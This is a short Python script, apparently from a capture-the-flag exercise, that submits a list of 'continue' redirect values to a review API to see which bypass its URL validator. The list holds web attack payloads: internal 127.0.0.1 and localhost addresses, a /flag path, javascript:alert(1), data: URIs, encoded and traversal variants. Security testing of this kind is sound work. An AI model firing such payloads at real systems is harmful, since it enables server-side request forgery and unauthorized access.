#!/usr/bin/env python3
"""Проверка валидатора url: какие значения continue принимает API, без ожидания терминала."""
import json, urllib.request, urllib.error, urllib.parse, time

BASE = 'http://89.108.127.99:8099'

def req(path, data=None, method=None, timeout=8):
    body = json.dumps(data).encode() if data is not None else None
    r = urllib.request.Request(BASE + path, data=body, method=method,
                               headers={'Content-Type': 'application/json'})
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace'), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace'), dict(e.headers)
    except Exception as e:
        return 0, repr(e), {}

print('=== 403-ная страница рабочего места ===')
c, t, h = req('/staff/desk')
print(c, h.get('Location'), t[:400])
print()
print('=== continue без экранирования (сырой вид в url) ===')
raws = [
    '/staff/auth?continue=/staff/desk',
    '/staff/auth?continue=http://127.0.0.1:5000/staff/desk',
    '/staff/auth?continue=http://127.0.0.1:5000/',
    '/staff/auth?continue=//127.0.0.1:5000/staff/desk',
    '/staff/auth?continue=//127.0.0.1:5000',
    '/staff/auth?continue=http://localhost:5000/',
    '/staff/auth?continue=http://0.0.0.0:5000/',
    '/staff/auth?continue=/api/snapshots/RCP-2610-047',
    '/staff/auth?continue=..%2f..%2f',
    '/staff/auth?continue=',
    '/staff/auth?continue=%68%74%74%70%3a%2f%2f%31%32%37%2e%30%2e%30%2e%31%3a%35%30%30%30%2f',
    '/staff/auth?continue=http://127.0.0.1:5000/flag',
    '/staff/auth?continue=javascript:alert(1)',
    '/staff/auth?continue=data:text/html,1',
    '/staff/auth?continue=/staff/desk&x=1',
    '/staff/auth?continue[]=/staff/desk',
    '/staff/auth?CONTINUE=/staff/desk',
    '/staff/auth/?continue=/staff/desk',
    '/staff/auth#x?continue=/staff/desk',
    '/staff/auth?continue=/staff/desk#',
]
# 429 («предыдущая ещё на контроле») означает, что валидатор url уже прошёл:
# проверка порядка — сначала синтаксис ссылки, потом ограничение на одну активную.
accepted = []
for u in raws:
    c, t, h = req('/api/reviews', {'reference': 'INC-2610-047', 'url': u}, 'POST', timeout=6)
    if c in (200, 201, 202):
        mark, rid = 'ПРИНЯТО', True
    elif c == 429:
        mark, rid = 'ПРИНЯТО (слот занят)', True
    else:
        mark, rid = 'отклонено', False
    print('%-72s %s %-24s %s' % (u[:70], c, mark, t[:110].replace('\n', ' ')))
    if rid:
        accepted.append(u)
    time.sleep(0.3)
print()
print('форм, прошедших валидатор:', len(accepted))
for u in accepted:
    print('  ', u)
